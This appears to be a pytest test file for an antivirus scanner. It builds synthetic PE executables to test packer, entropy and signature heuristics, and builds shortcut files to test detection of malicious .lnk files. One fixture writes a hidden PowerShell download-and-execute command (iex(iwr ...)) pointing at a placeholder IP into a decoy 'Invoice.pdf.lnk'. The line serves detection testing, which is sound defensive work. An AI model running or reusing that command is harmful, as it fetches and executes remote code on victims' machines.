import os
import struct

from yungav import filecheck
from yungav.config import Settings
from yungav.filecheck import check_lnk, check_pe, entropy, parse_pe
from yungav.scanner import Engine
from yungav.signatures import ClamAV, HashDB

X, W, CODE = 0x20000000, 0x80000000, 0x20


def build_pe(sections, entry=0x1000, signed=False):
    """sections: list of (name, characteristics, raw bytes). Returns a minimal PE32+."""
    e_lfanew = 0x40
    opt_size = 240
    hdr_end = e_lfanew + 4 + 20 + opt_size + 40 * len(sections)
    raw_ptr = (hdr_end + 0x1FF) & ~0x1FF
    dos = bytearray(b"MZ" + b"\0" * (e_lfanew - 2))
    struct.pack_into("<I", dos, 0x3C, e_lfanew)
    coff = struct.pack("<HHIIIHH", 0x8664, len(sections), 0, 0, 0, opt_size, 0x22)
    opt = bytearray(opt_size)
    struct.pack_into("<HBBIIII", opt, 0, 0x20B, 14, 0, 0, 0, 0, entry)
    struct.pack_into("<I", opt, 108, 16)  # NumberOfRvaAndSizes
    if signed:
        struct.pack_into("<II", opt, 112 + 4 * 8, 0x4000, 0x200)
    table = b""
    body = b""
    va = 0x1000
    for name, chars, data in sections:
        table += name.ljust(8, b"\0") + struct.pack("<IIII", len(data), va, len(data), raw_ptr + len(body))
        table += b"\0" * 12 + struct.pack("<I", chars)
        body += data
        va += (len(data) + 0xFFF) & ~0xFFF
    head = bytes(dos) + b"PE\0\0" + coff + bytes(opt) + table
    return head.ljust(raw_ptr, b"\0") + body


CODE_BYTES = bytes(range(64)) * 128  # low-entropy, code-like
RANDOM = os.urandom(64 * 1024)


def test_entropy():
    assert entropy(b"\0" * 1000) == 0
    assert entropy(RANDOM) > 7.9


def test_parser_reads_sections_and_signature():
    pe = parse_pe(build_pe([(b".text", X | CODE, CODE_BYTES)], signed=True))
    assert pe["signed"] and pe["sections"][0]["name"] == b".text"
    assert parse_pe(b"MZ garbage") is None


def test_normal_program_is_clean(tmp_path):
    f = tmp_path / "app.exe"
    f.write_bytes(build_pe([(b".text", X | CODE, CODE_BYTES), (b".data", W, b"\0" * 4096)]))
    assert check_pe(f) == []


def packed():
    return build_pe([(b"UPX0", X | W, b"\0" * 512), (b"UPX1", X | W, RANDOM), (b".evil", W, b"\0" * 512)],
                    entry=0x1000 + 0x1000 + 0x10000 + 0x10)  # entry in the last, non-exec section


def test_packed_unsigned_program_is_flagged(tmp_path, monkeypatch):
    # pytest's tmp folder is itself in Temp on Windows; only count Downloads here
    monkeypatch.setattr(filecheck, "RISKY_DIRS", ("\\downloads\\",))
    f = tmp_path / "tool.exe"
    f.write_bytes(packed())
    d = check_pe(f)
    assert d and d[0].name == "Heuristic.PackedProgram" and d[0].severity == "medium"
    assert "UPX" in d[0].detail


def test_packed_in_downloads_is_high(tmp_path, monkeypatch):
    monkeypatch.setattr(filecheck, "RISKY_DIRS", ("\\downloads\\",))
    (tmp_path / "Downloads").mkdir()
    f = tmp_path / "Downloads" / "tool.exe"
    f.write_bytes(packed())
    assert check_pe(f)[0].severity == "high"


def test_signed_packed_program_is_trusted(tmp_path):
    f = tmp_path / "game.exe"
    f.write_bytes(build_pe([(b"UPX0", X | W, b"\0" * 512), (b"UPX1", X | W, RANDOM)], signed=True))
    assert check_pe(f) == []


def lnk(args: str) -> bytes:
    return b"L\0\0\0\x01\x14\x02\0" + b"\0" * 68 + ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe "
                                                   + args).encode("utf-16-le")


def test_malicious_shortcut(tmp_path):
    f = tmp_path / "Invoice.pdf.lnk"
    f.write_bytes(lnk("-w hidden -nop -c iex(iwr http://198.51.100.7/a.ps1)"))
    d = check_lnk(f)
    assert d and d[0].name == "Heuristic.MaliciousShortcut" and d[0].severity == "high"


def test_plain_powershell_shortcut_is_fine(tmp_path):
    f = tmp_path / "Windows PowerShell.lnk"
    f.write_bytes(lnk(""))
    assert check_lnk(f) == []


def test_engine_runs_structure_checks(tmp_path):
    f = tmp_path / "tool.exe"
    f.write_bytes(packed())
    s = Settings()
    assert Engine(s, HashDB(), ClamAV()).scan_file(f)[0].name == "Heuristic.PackedProgram"
    s.update({"structure_checks": False})
    assert Engine(s, HashDB(), ClamAV()).scan_file(f) == []
